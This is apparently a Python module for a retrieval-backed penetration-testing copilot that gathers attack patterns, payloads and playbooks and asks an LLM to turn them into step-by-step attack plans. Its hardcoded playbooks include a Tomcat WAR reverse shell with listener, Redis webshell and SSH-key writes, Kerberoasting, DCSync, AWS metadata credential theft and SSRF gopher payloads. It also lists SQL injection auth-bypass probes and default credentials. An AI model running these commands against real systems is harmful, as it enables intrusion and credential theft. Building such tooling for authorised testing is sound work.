"""
Unified Pentest Copilot & RAG Knowledge Base Advisor
Allows human pentesters to ask natural-language questions when stuck during an assessment.
Queries all 4 Vector Knowledge Bases (CAPEC, Nuclei, SecLists Payloads, API Schemas)
and synthesizes actionable attack scenarios, ready-to-use payloads, and CLI commands.
"""

import asyncio
import json
import logging
import re
import sys
import time
from pathlib import Path
from typing import Any, Dict, List, Optional

from core.capec_rag import capec_vector_rag
from core.nuclei_rag import nuclei_vector_rag
from core.payload_rag import payload_vector_rag
from core.api_rag import api_vector_rag
from core.pentest_knowledge_engine import pentest_engine, PentestKnowledgeEngine, PentestPlan
from config import config

logger = logging.getLogger("ai_asset_discovery.core.advisor")


class PentestRAGAdvisor:
    """
    Intelligent Offensive Security Copilot powered by Multi-Vector RAG.
    Connects human operator queries with MITRE CAPEC, Nuclei templates, SecLists payloads,
    and target API schemas.
    """

    @staticmethod
    def query_knowledge_bases(query: str, top_k_each: int = 4) -> Dict[str, Any]:
        """
        Simultaneously queries all vector stores for relevant attack techniques,
        templates, and payloads in sub-50ms.
        """
        t0 = time.time()

        # 1. Decompose Query Intent & Identify Technical Surface
        q_lower = query.lower()
        is_auth_query = any(k in q_lower for k in ("login", "auth", "signin", "sign-in", "password", "credential", "session", "lockout", "user enum"))
        is_upload_query = any(k in q_lower for k in ("upload", "file upload", "attachment", "avatar", "webshell"))
        is_idor_query = any(k in q_lower for k in ("idor", "bola", "authorization", "tenant", "access control"))
        is_ssrf_query = any(k in q_lower for k in ("ssrf", "webhook", "loopback", "metadata", "url fetch"))

        # Semantic query refinement for vector matching
        capec_query = query
        if is_auth_query:
            capec_query = "Password Brute Forcing Credential Stuffing Try Common Default Passwords SQL Injection Authentication Bypass"
        elif is_upload_query:
            capec_query = "Unrestricted File Upload File Execution File Path Traversal"

        # 1. MITRE CAPEC Attack Patterns
        capec_hits = capec_vector_rag.query_semantic(capec_query, top_k=top_k_each)

        # 2. Nuclei Scan Templates
        nuclei_query = "login auth brute-force" if is_auth_query else query
        nuclei_hits = nuclei_vector_rag.query_semantic(nuclei_query, top_k=top_k_each, min_severity="medium")

        # 3. SecLists Exploitation Payloads (Surface-Aware & Filtered)
        payload_hits = []
        if is_auth_query:
            # High-signal login testing payloads: SQLi Auth Bypass + NoSQLi Auth Bypass + Rate Limit Headers + Default Creds
            sqli_auth = payload_vector_rag.query_semantic("admin' OR 1=1-- authentication bypass", top_k=6, vuln_type_filter="sqli")
            nosql_auth = payload_vector_rag.query_semantic("nosql authentication bypass $gt $ne", top_k=4, vuln_type_filter="nosqli")
            
            seen_p = set()
            for p in sqli_auth:
                p_text = p.get("payload", "").strip()
                if p_text and p_text not in seen_p:
                    seen_p.add(p_text)
                    payload_hits.append(p)
            for p in nosql_auth:
                p_text = p.get("payload", "").strip()
                if p_text and p_text not in seen_p:
                    seen_p.add(p_text)
                    payload_hits.append(p)
            
            # Rate limiting / IP spoofing bypass vectors
            rate_headers = [
                {"payload": "X-Forwarded-For: 127.0.0.1", "vuln_type": "rate_limit_bypass", "sub_category": "Client IP Spoofing", "tech_stack": "HTTP Headers"},
                {"payload": "X-Forwarded-Host: 127.0.0.1", "vuln_type": "rate_limit_bypass", "sub_category": "Host Header", "tech_stack": "HTTP Headers"},
                {"payload": "X-Real-IP: 127.0.0.1", "vuln_type": "rate_limit_bypass", "sub_category": "Reverse Proxy Header", "tech_stack": "HTTP Headers"},
                {"payload": "Client-IP: 127.0.0.1", "vuln_type": "rate_limit_bypass", "sub_category": "Gateway Header", "tech_stack": "HTTP Headers"},
            ]
            for rh in rate_headers:
                payload_hits.append(rh)

            # Common default credentials
            default_creds = [
                {"payload": "admin:admin", "vuln_type": "default_credentials", "sub_category": "Admin Default", "tech_stack": "Standard"},
                {"payload": "admin:password", "vuln_type": "default_credentials", "sub_category": "Admin Default", "tech_stack": "Standard"},
                {"payload": "root:root", "vuln_type": "default_credentials", "sub_category": "Root Default", "tech_stack": "UNIX/Embedded"},
                {"payload": "test:test", "vuln_type": "default_credentials", "sub_category": "Staging/QA Default", "tech_stack": "Standard"},
            ]
            for dc in default_creds:
                payload_hits.append(dc)
        else:
            vuln_filter = None
            for vclass in ["sqli", "cmdi", "lfi", "xss", "ssti", "ssrf", "xxe", "nosqli", "crlf"]:
                if vclass in q_lower or (vclass == "sqli" and "sql" in q_lower) or (vclass == "cmdi" and ("command" in q_lower or "rce" in q_lower)) or (vclass == "lfi" and ("inclusion" in q_lower or "traversal" in q_lower)):
                    vuln_filter = vclass
                    break
            payload_hits = payload_vector_rag.query_semantic(query, top_k=8, vuln_type_filter=vuln_filter)

        # 4. Target API Endpoints (if API query)
        api_hits = []
        if any(k in q_lower for k in ("api", "endpoint", "route", "swagger", "openapi", "bola", "idor", "token")):
            api_hits = api_vector_rag.query_semantic(query, top_k=top_k_each)

        # 5. HackTricks & HackTricks Cloud Offensive Security Encyclopedia
        hacktricks_hits = []
        try:
            from core.hacktricks_rag import hacktricks_vector_rag
            ht_query = "authentication login bypass methodology brute force sql injection" if is_auth_query else query
            hacktricks_hits = hacktricks_vector_rag.query_semantic(ht_query, top_k=3)
        except Exception as e:
            logger.debug(f"HackTricks retrieval error: {e}")

        # 6. OWASP Web Security Testing Guide (WSTG) & PortSwigger Research (Hybrid Graph RAG)
        wstg_hits = []
        try:
            from core.hybrid_graph_rag import hybrid_graph_rag
            wstg_query = "WSTG-ATHN testing authentication bypass brute force user enumeration account lockout" if is_auth_query else query
            wstg_hits = hybrid_graph_rag.search(wstg_query, top_k=4)
        except Exception as e:
            logger.debug(f"Hybrid Graph RAG retrieval error: {e}")

        retrieval_time_ms = (time.time() - t0) * 1000

        return {
            "query": query,
            "retrieval_time_ms": round(retrieval_time_ms, 2),
            "capec_patterns": capec_hits,
            "nuclei_templates": nuclei_hits,
            "seclists_payloads": payload_hits,
            "api_endpoints": api_hits,
            "hacktricks_guides": hacktricks_hits,
            "wstg_methodologies": wstg_hits,
        }

    @staticmethod
    def _extract_hacktricks_guide(filepath: str, section_title: str, query: str = "", max_chars: int = 2200) -> str:
        """
        Dynamically extracts the actual text, tactical instructions, and code blocks
        for a section from the HackTricks markdown file. Automatically skips bibliography
        link references to extract actionable commands and payloads.
        """
        try:
            fpath = Path(filepath)
            if not fpath.is_file():
                return ""
            c = fpath.read_text(encoding="utf-8", errors="ignore")
        except Exception:
            return ""

        # Clean markdown includes, figures, and images
        c = re.sub(r"\{\{#include.*?\}\}", "", c)
        c = re.sub(r"!\[.*?\]\(.*?\)", "", c)
        c = re.sub(r"<figure>.*?</figure>", "", c, flags=re.DOTALL)

        secs = list(re.finditer(r"^##\s+(.+)$", c, re.MULTILINE))
        if not secs:
            return c[:max_chars].strip()

        preamble = c[:secs[0].start()].strip()
        # Remove top level H1 if present
        preamble = re.sub(r"^#\s+.*?\n", "", preamble).strip()

        # Build candidate sections: (header, body)
        candidates = []
        if len(preamble) >= 80:
            candidates.append(("Overview", preamble))

        for i, m in enumerate(secs):
            h = m.group(1).strip()
            # Skip pure reference headers
            if h.lower() in ("references", "reference", "resources"):
                continue
            start = m.end()
            end = secs[i + 1].start() if i + 1 < len(secs) else len(c)
            b = c[start:end].strip()
            # If body is mostly link references, skip
            link_count = len(re.findall(r"\[.*?\]\(http", b))
            if link_count >= 4 and len(b) < link_count * 70:
                continue
            candidates.append((h, b))

        if not candidates:
            # If all sections were references, the preamble has the actual content
            if preamble:
                return preamble[:max_chars].strip()
            return c[:max_chars].strip()

        # Score candidates against target_sec and query
        target_sec = section_title.lower()
        q_lower = query.lower()

        # Priority 1: Exact or substring match for target_sec
        for h, b in candidates:
            if h.lower() == target_sec or target_sec in h.lower() or h.lower() in target_sec:
                return f"### {h}\n{b[:max_chars].strip()}" if h != "Overview" else b[:max_chars].strip()

        # Priority 2: Query keywords (payload, bypass, exploit, rce, etc.)
        for h, b in candidates:
            h_low = h.lower()
            if any(k in h_low for k in ("payload", "bypass", "auth", "exploit", "attack", "technique")):
                return f"### {h}\n{b[:max_chars].strip()}"

        # Priority 3: First candidate with good technical content
        for h, b in candidates:
            if len(b) >= 100:
                return f"### {h}\n{b[:max_chars].strip()}" if h != "Overview" else b[:max_chars].strip()

        return candidates[0][1][:max_chars].strip()

    @staticmethod
    def _generate_tailored_playbook(query: str, rag_results: Dict[str, Any]) -> List[str]:
        """
        Generates scenario-specific tactical next steps dynamically extracted from RAG offensive knowledge.
        """
        q = query.lower()

        # 1. Dynamically extract tactical steps from HackTricks and PortSwigger guides in rag_results
        extracted_steps: List[str] = []
        guides = rag_results.get("hacktricks_guides") or rag_results.get("hacktricks") or []
        for g in guides[:3]:
            title = g.get("title") or g.get("section") or "Methodology"
            content = g.get("content") or g.get("summary") or ""
            for line in content.split("\n"):
                line_str = line.strip()
                if (line_str.startswith(("- ", "* ", "1.", "2.", "3.", "4.", "5.")) or "`" in line_str) and len(line_str) > 20:
                    clean = re.sub(r"^[-*\d.]+\s*", "", line_str).strip()
                    if clean and not any(clean in s for s in extracted_steps):
                        extracted_steps.append(f"**{title}**: {clean[:160]}")
                        if len(extracted_steps) >= 4:
                            break
            if len(extracted_steps) >= 5:
                break

        if extracted_steps:
            return extracted_steps

        # 2. Rich tactical guidance for common enterprise services
        if "tomcat" in q:
            return [
                "**Authenticate to Manager**: Navigate to `http://<TARGET>:8080/manager/html` and log in with identified credentials.",
                "**Verify Role Permissions**: Confirm if account holds `manager-gui` (HTML upload) or `manager-script` (curl/CLI text API).",
                "**Generate WAR Reverse Shell**: Run `msfvenom -p java/jsp_shell_reverse_tcp LHOST=<YOUR_IP> LPORT=4444 -f war -o shell.war`",
                "**Deploy WAR File**: Upload via web interface 'WAR file to deploy' section, or via CLI: `curl --upload-file shell.war -u 'user:pass' 'http://<TARGET>:8080/manager/text/deploy?path=/shell'`",
                "**Trigger & Catch Shell**: Start listener (`nc -lvnp 4444`), then execute `curl http://<TARGET>:8080/shell/shell.jsp`.",
                "**Post-Exploitation**: Inspect `conf/tomcat-users.xml`, search for cleartext DB passwords in `conf/server.xml` and `conf/context.xml`."
            ]

        if "redis" in q:
            return [
                "**Verify Unauthenticated Access**: Run `redis-cli -h <TARGET> info` to inspect Redis version and OS.",
                "**Check Config Directory**: Execute `CONFIG GET dir` and `CONFIG GET dbfilename` to test write privileges.",
                "**Vector A (SSH Key Write)**: Set dir to `/root/.ssh/`, filename `authorized_keys`, and write public key string.",
                "**Vector B (Webroot PHP Shell)**: If Apache/Nginx is present, set dir to `/var/www/html/` and save a PHP shell.",
                "**Vector C (Cron Job)**: On Linux, set dir to `/var/spool/cron/crontabs/` or `/etc/cron.d/` with shell payload.",
                "**Vector D (Rogue Server RCE)**: If Redis >= 4.0 and sandboxed, use `redis-rogue-server` to load a compiled `.so` module."
            ]

        if "kerberoast" in q or "getuserspns" in q:
            return [
                "**Discover SPNs**: Request service tickets with `impacket-GetUserSPNs <DOMAIN>/<USER>:<PASS> -dc-ip <DC_IP> -request`",
                "**Extract Hashes**: Output hashes to file: `impacket-GetUserSPNs ... -outputfile kerberoast.hashes`",
                "**Crack Hashes Offline**: Run Hashcat against wordlist: `hashcat -m 13100 kerberoast.hashes /path/to/passwords.txt --force`",
                "**Privilege Pivot**: Use cracked service account credentials to access WinRM, SMB, or SQL Server instances."
            ]

        if "as-rep" in q or "dont_req_preauth" in q:
            return [
                "**Query No-Preauth Users**: Run `impacket-GetNPUsers <DOMAIN>/ -usersfile users.txt -no-pass -dc-ip <DC_IP> -format hashcat -outputfile asrep.hashes`",
                "**Crack Ticket Offline**: Run `hashcat -m 18200 asrep.hashes /path/to/passwords.txt -r rules/best64.rule`",
                "**Enumerate Domain**: Authenticate with cracked credential via BloodHound (`bloodhound-python`) to map escalation paths."
            ]

        if "dcsync" in q or "ntds" in q or "secretsdump" in q:
            return [
                "**Verify Replication Rights**: Confirm user has `DS-Replication-Get-Changes` and `DS-Replication-Get-Changes-All`.",
                "**Execute DCSync**: Run `impacket-secretsdump <DOMAIN>/<USER>:<PASS>@<DC_IP> -just-dc-ntlm`",
                "**Golden Ticket / Pass-the-Hash**: Use extracted `krbtgt` NTLM hash to forge Golden Tickets (`impacket-ticketer`)."
            ]

        if "aws" in q or "imds" in q or "s3" in q:
            return [
                "**Extract Role Credentials**: Query `http://169.254.169.254/latest/meta-data/iam/security-credentials/<ROLE_NAME>` for AccessKey, SecretKey, Token.",
                "**Bypass IMDSv2 (if required)**: Issue PUT request: `TOKEN=$(curl -X PUT 'http://169.254.169.254/latest/api/token' -H 'X-aws-ec2-metadata-token-ttl-seconds: 21600')`",
                "**Enumerate Permissions**: Run `aws sts get-caller-identity` followed by `pacu` or `enumerate-iam`.",
                "**Privilege Escalation**: Test known policy escalations (e.g. `iam:PassRole` + `ec2:RunInstances`, `iam:CreateAccessKey`, `lambda:UpdateFunctionCode`)."
            ]

        if "ssrf" in q:
            return [
                "**Probe Internal Network**: Test access to `127.0.0.1`, `localhost`, and internal RFC1918 subnets (`10.0.0.0/8`, `172.16.0.0/12`, `192.168.0.0/16`).",
                "**Cloud Metadata Check**: Target `http://169.254.169.254` (AWS/GCP/Azure) and `http://metadata.google.internal` (with `Metadata-Flavor: Google`).",
                "**Protocol Smuggling**: Test URL schemes: `file:///etc/passwd`, `gopher://127.0.0.1:6379/_*1%0d%0a$4%0d%0ainfo%0d%0a`, `dict://`.",
                "**Bypass Filters**: Use alternate IP encodings (decimal, hex, octal: `2130706433`), 0.0.0.0, or DNS rebinding (`rbndr.us`)."
            ]

        # 3. Dynamic Structured Pentest Playbook for Arbitrary Technologies
        return [
            f"**Baseline Characterization**: Send benign baseline probes to establish response status, body structure, and latency for `{query[:40]}`.",
            "**Differential Input Fuzzing**: Mutate inputs with boundary delimiters, arithmetic probes, and type juggling to identify parsing divergence.",
            "**Exploitation & Capability Verification**: Apply top retrieved payloads to confirm security invariant breakdown (unauthorized data disclosure, RCE, or state mutation).",
            "**Remediation & Hardening**: Implement parameterized interfaces, contextual output escaping, and principle-of-least-privilege access controls."
        ]

    @classmethod
    def advise(cls, query: str, explain: bool = False) -> str:
        """Runs the Target-Aware Pentest Knowledge Engine in sub-200ms."""
        return pentest_engine.generate_markdown(query, explain=explain)

    @classmethod
    def advise_plan(cls, query: str, explain: bool = False) -> PentestPlan:
        """Returns the structured PentestPlan object (Mode B for Burp MCP agent)."""
        return pentest_engine.analyze(query, explain=explain)

    @classmethod
    def format_advisor_response(cls, rag_results: Dict[str, Any], explain: bool = False) -> str:
        """
        Synthesizes the retrieved multi-vector knowledge into a structured,
        operational pentest test plan via PentestKnowledgeEngine.
        """
        query = rag_results.get("query", "")
        if query:
            return pentest_engine.generate_markdown(query, explain=explain)

        dur = rag_results.get("retrieval_time_ms", 0.0)
        lines = [
            f"### 🛡️ RAG Pentest Advisor Analysis ({dur:.1f}ms)",
            f"> **Operator Scenario**: *\"{query}\"*",
            "",
        ]

        sec_idx = 1

        # 1. Threat Modeling & Adversary Attack Path (CAPEC)
        valid_capec = [c for c in capec if c.get("similarity_score", 1.0) >= 0.45]
        if valid_capec:
            lines.append(f"#### {sec_idx}. Adversary Attack Path & Chaining Scenario (CAPEC)")
            sec_idx += 1
            for c in valid_capec[:2]:
                lines.append(f"* **{c['name']} ({c['capec_id']})** — Severity: `{c.get('severity', 'High')}`")
                raw_desc = c.get("description", "")
                clean_desc = re.sub(r"<[^>]+>", "", raw_desc).replace("\n", " ").strip()
                desc_snippet = (clean_desc[:220] + "...") if len(clean_desc) > 220 else clean_desc
                lines.append(f"  * **Mechanism**: {desc_snippet}")
                if c.get("prerequisites"):
                    raw_prereq = re.sub(r"<[^>]+>", "", str(c["prerequisites"])).replace("\n", " ").strip()
                    prereq = (raw_prereq[:160] + "...") if len(raw_prereq) > 160 else raw_prereq
                    lines.append(f"  * **Prerequisite**: `{prereq}`")
                if c.get("cwes"):
                    lines.append(f"  * **Associated CWEs**: {', '.join(c['cwes'][:4])}")
            lines.append("")

        # 2. Targeted Exploitation & Injection Payloads (SecLists)
        q_lower = query.lower()
        wants_payloads = any(k in q_lower for k in ("payload", "sqli", "sql", "xss", "ssrf", "lfi", "rfi", "ssti", "cmdi", "command", "jwt", "traversal", "injection", "fuzz", "login", "auth", "bypass", "test", "credential", "methodology", "step"))
        if payloads and wants_payloads:
            lines.append(f"#### {sec_idx}. Ready-to-Test Injection & Auth Bypass Payloads (from SecLists)")
            sec_idx += 1
            lines.append("Copy and inject into target parameters or headers:")
            lines.append("```text")
            for p in payloads[:12]:
                raw_payload = p.get("payload", "").strip()
                vtype = p.get("vuln_type", "").upper()
                subcat = p.get("sub_category", "")
                tech = p.get("tech_stack", "")
                header_tag = f"[{vtype}" + (f" | {subcat}" if subcat else "") + (f" | {tech}" if tech else "") + "]"
                lines.append(f"{header_tag} {raw_payload}")
            lines.append("```")
            lines.append("")

        # 3. OWASP Web Security Testing Guide (WSTG) Methodologies
        wstg_guides = rag_results.get("wstg_methodologies", [])
        if wstg_guides:
            lines.append(f"#### {sec_idx}. OWASP Web Security Testing Guide (WSTG) Methodologies")
            sec_idx += 1
            for w in wstg_guides[:3]:
                w_title = w.get("title", "")
                w_cat = w.get("category", "")
                w_content = w.get("content", "")
                w_lines = [l for l in w_content.split("\n") if l.strip() and not l.startswith("#") and not l.startswith("OWASP")][:4]
                summary = " ".join(w_lines)[:350]
                lines.append(f"* **{w_title}** (`{w_cat}`)")
                if summary:
                    lines.append(f"  * {summary}...")
            lines.append("")

        # 4. Pinpointed Verification Scan (Nuclei)
        # Filter for templates strictly relevant to query context
        relevant_nuclei = [n for n in nuclei if n.get("similarity_score", 1.0) >= 0.72]
        if relevant_nuclei:
            lines.append(f"#### {sec_idx}. Recommended Automated Scan Templates (Nuclei)")
            sec_idx += 1
            lines.append("Execute these targeted templates directly to verify the vulnerability:")
            template_paths = []
            for n in relevant_nuclei[:3]:
                tname = n.get("name", n.get("template_id"))
                sev = n.get("severity", "medium").upper()
                fp = n.get("filepath", "")
                lines.append(f"* **[{sev}] {tname}** (`{Path(fp).name}`)")
                if fp:
                    template_paths.append(fp)

            if template_paths:
                sample_t = template_paths[0]
                lines.append("")
                lines.append("**Quick Execution Command:**")
                lines.append(f"```bash\nnuclei -u <TARGET_URL> -t \"{sample_t}\" -duc\n```")
            lines.append("")

        # 5. Correlated Target API Endpoints (if relevant)
        if apis:
            lines.append(f"#### {sec_idx}. Correlated Target API Endpoints")
            sec_idx += 1
            for a in apis[:3]:
                lines.append(f"* `{a['method']}` **{a['path']}** (Path Params: `{a['path_params']}`) [BOLA Candidate: `{a['is_bola_candidate']}`]")
            lines.append("")

        # 6. HackTricks & HackTricks Cloud Wiki Guidance (With Code Blocks & Full Excerpts)
        if hacktricks:
            lines.append(f"#### {sec_idx}. HackTricks Tactical Exploitation Methodology")
            sec_idx += 1
            for h in hacktricks[:2]:
                repo = h.get("repo", "HackTricks")
                title = h.get("title", "")
                sec = h.get("section", "")
                cat = h.get("category", "")
                fpath = h.get("filepath", "")
                score = h.get("similarity_score", 0.0)

                lines.append(f"##### 📖 [{repo}] {title} > {sec} (Match: `{score:.2f}`) [`{cat}`]")

                # Dynamically extract real guide content & code blocks from the source markdown
                guide_text = cls._extract_hacktricks_guide(fpath, sec, query=query, max_chars=1800)
                if guide_text:
                    lines.append(guide_text)
                else:
                    lines.append(f"*Reference file: `{Path(fpath).name}`*")
                lines.append("")

        # 7. Strategic Actionable Next Steps
        lines.append(f"#### {sec_idx}. Actionable Next Steps & Execution Playbook")
        steps = cls._generate_tailored_playbook(query, rag_results)
        for i, s in enumerate(steps, 1):
            lines.append(f"{i}. {s}")

        return "\n".join(lines)

    @classmethod
    def advise_on_graph_node(cls, node_id: str, graph: Any) -> str:
        """
        Advises the operator on a specific node within the AttackSurfaceKnowledgeGraph.
        Triggers lazy enrichment on the node, inspects parent/child edges, and outputs
        the pinpointed tactical next steps.
        """
        node = graph.nodes.get(node_id)
        if not node:
            return f"? Node '{node_id}' not found in active Attack Surface Knowledge Graph."

        guidance = graph.ensure_enriched(node_id)

        lines = [
            f"### ?? Graph-RAG Node Analysis: `{node.id}` ({node.type.upper()})",
            f"> **Target Asset / Primitive**: *{node.label}*",
            "",
            "#### 1. Topological Relationships in Attack Graph",
        ]

        in_edges = [e for e in graph.edges if e.target == node_id]
        if in_edges:
            lines.append("**Preconditions / Reachability Paths:**")
            for e in in_edges:
                src = graph.nodes.get(e.source)
                src_label = src.label if src else e.source
                lines.append(f"* `{src_label}` ??[{e.relation}]??? `{node.label}`")
        else:
            lines.append("*Direct root entry point (no inbound prerequisites).*")
        lines.append("")

        out_edges = [e for e in graph.edges if e.source == node_id]
        if out_edges:
            lines.append("**Unlocked Attack Paths:**")
            for e in out_edges:
                tgt = graph.nodes.get(e.target)
                tgt_label = tgt.label if tgt else e.target
                lines.append(f"* `{node.label}` ??[{e.relation}]??? `{tgt_label}`")
            lines.append("")

        if guidance.get("hacktricks_guides"):
            lines.append("#### 2. Tactical Methodologies (from HackTricks)")
            for h in guidance["hacktricks_guides"]:
                lines.append(f"* **[{h.get('repo', 'HackTricks')}] {h.get('title')} > {h.get('section')}** (`{h.get('category')}`)")
            lines.append("")

        if guidance.get("nuclei_templates"):
            lines.append("#### 3. Recommended Automated Scan Templates (Nuclei)")
            for t in guidance["nuclei_templates"][:3]:
                lines.append(f"* `{Path(t).name}`")
            lines.append("")

        lines.append("#### 4. Immediate Recommended Action")
        steps = cls._generate_tailored_playbook(node.label, guidance)
        for i, s in enumerate(steps[:4], 1):
            lines.append(f"{i}. {s}")

        return "\n".join(lines)

    @classmethod
    async def advise_with_llm(cls, query: str) -> str:
        """
        Combines multi-vector RAG retrieval with the configured LLM provider
        for deep contextual reasoning and synthesis.
        High-speed direct completion with strict offensive testing guardrails.
        """
        rag_data = cls.query_knowledge_bases(query)
        rag_markdown = cls.format_advisor_response(rag_data)

        try:
            from services.llm_factory import get_llm_client

            # Surface-aware system instructions
            q_low = query.lower()
            is_auth = any(k in q_low for k in ("login", "auth", "signin", "password", "credential", "session", "lockout"))

            system_prompt = (
                "You are the Lead Senior Offensive Security Architect & Pentest Copilot.\n"
                "Your objective is to provide immediate, authoritative, structured, and actionable guidance.\n"
                "Rules:\n"
                "1. Structure your response into clear, numbered testing categories.\n"
                "2. For EVERY test category, provide the testing rationale AND exact copy-pasteable payloads in code blocks.\n"
                "3. Ground your guidance strictly in offensive methodology (OWASP WSTG, HackTricks, SecLists).\n"
            )
            if is_auth:
                system_prompt += (
                    "4. Testing surface is LOGIN / AUTHENTICATION: Focus strictly on:\n"
                    "   - Phase 1: Authentication Bypass (SQL Injection & NoSQL Injection)\n"
                    "   - Phase 2: Rate Limiting & Account Lockout / Credential Stuffing\n"
                    "   - Phase 3: Username Enumeration & Timing Oracle\n"
                    "   - Phase 4: Default & Weak Administrative Credentials\n"
                    "   - Phase 5: Session & Cookie Security (HttpOnly, Secure, SameSite, Fixation)\n"
                    "   DO NOT include XSS, LFI, SSTI, or unrelated vulnerabilities for login testing.\n"
                )

            # Compact knowledge context to keep inference sub-10 seconds
            compact_context = [
                f"Operator Scenario: \"{query}\"",
                "\n--- RETRIEVED KNOWLEDGE BASE PRIMITIVES ---",
            ]
            if rag_data.get("capec_patterns"):
                compact_context.append("Top CAPEC Attack Patterns:")
                for c in rag_data["capec_patterns"][:3]:
                    compact_context.append(f"- {c['name']} ({c['capec_id']})")
            if rag_data.get("seclists_payloads"):
                compact_context.append("\nTop Payloads / Headers:")
                for p in rag_data["seclists_payloads"][:12]:
                    compact_context.append(f"- [{p.get('vuln_type', 'vector')}] {p.get('payload')}")
            if rag_data.get("wstg_methodologies"):
                compact_context.append("\nOWASP WSTG Guidelines:")
                for w in rag_data["wstg_methodologies"][:3]:
                    compact_context.append(f"- {w.get('title')}")

            user_prompt = "\n".join(compact_context) + "\n\nSynthesize this into a structured, step-by-step pentest action plan with exact payloads and tests."

            llm_client = get_llm_client()
            full_prompt = f"{system_prompt}\n\n{user_prompt}"

            res = await llm_client.get_response(full_prompt)
            llm_text = res.text if hasattr(res, "text") else str(res)

            if llm_text and len(llm_text.strip()) > 50:
                provider = config.llm_provider.upper()
                cleaned = re.sub(r"(?s)<think>.*?</think>", "", llm_text).strip()
                header = f"### 🛡️ RAG Pentest Advisor (Synthesized with {provider})\n> **Operator Scenario**: *\"{query}\"*\n\n"
                return header + cleaned
        except Exception as e:
            logger.debug(f"LLM synthesis notice ({e}). Returning pure RAG report.")

        # Seamless fallback to rich RAG output
        return rag_markdown


# Global Singleton
pentest_advisor = PentestRAGAdvisor()

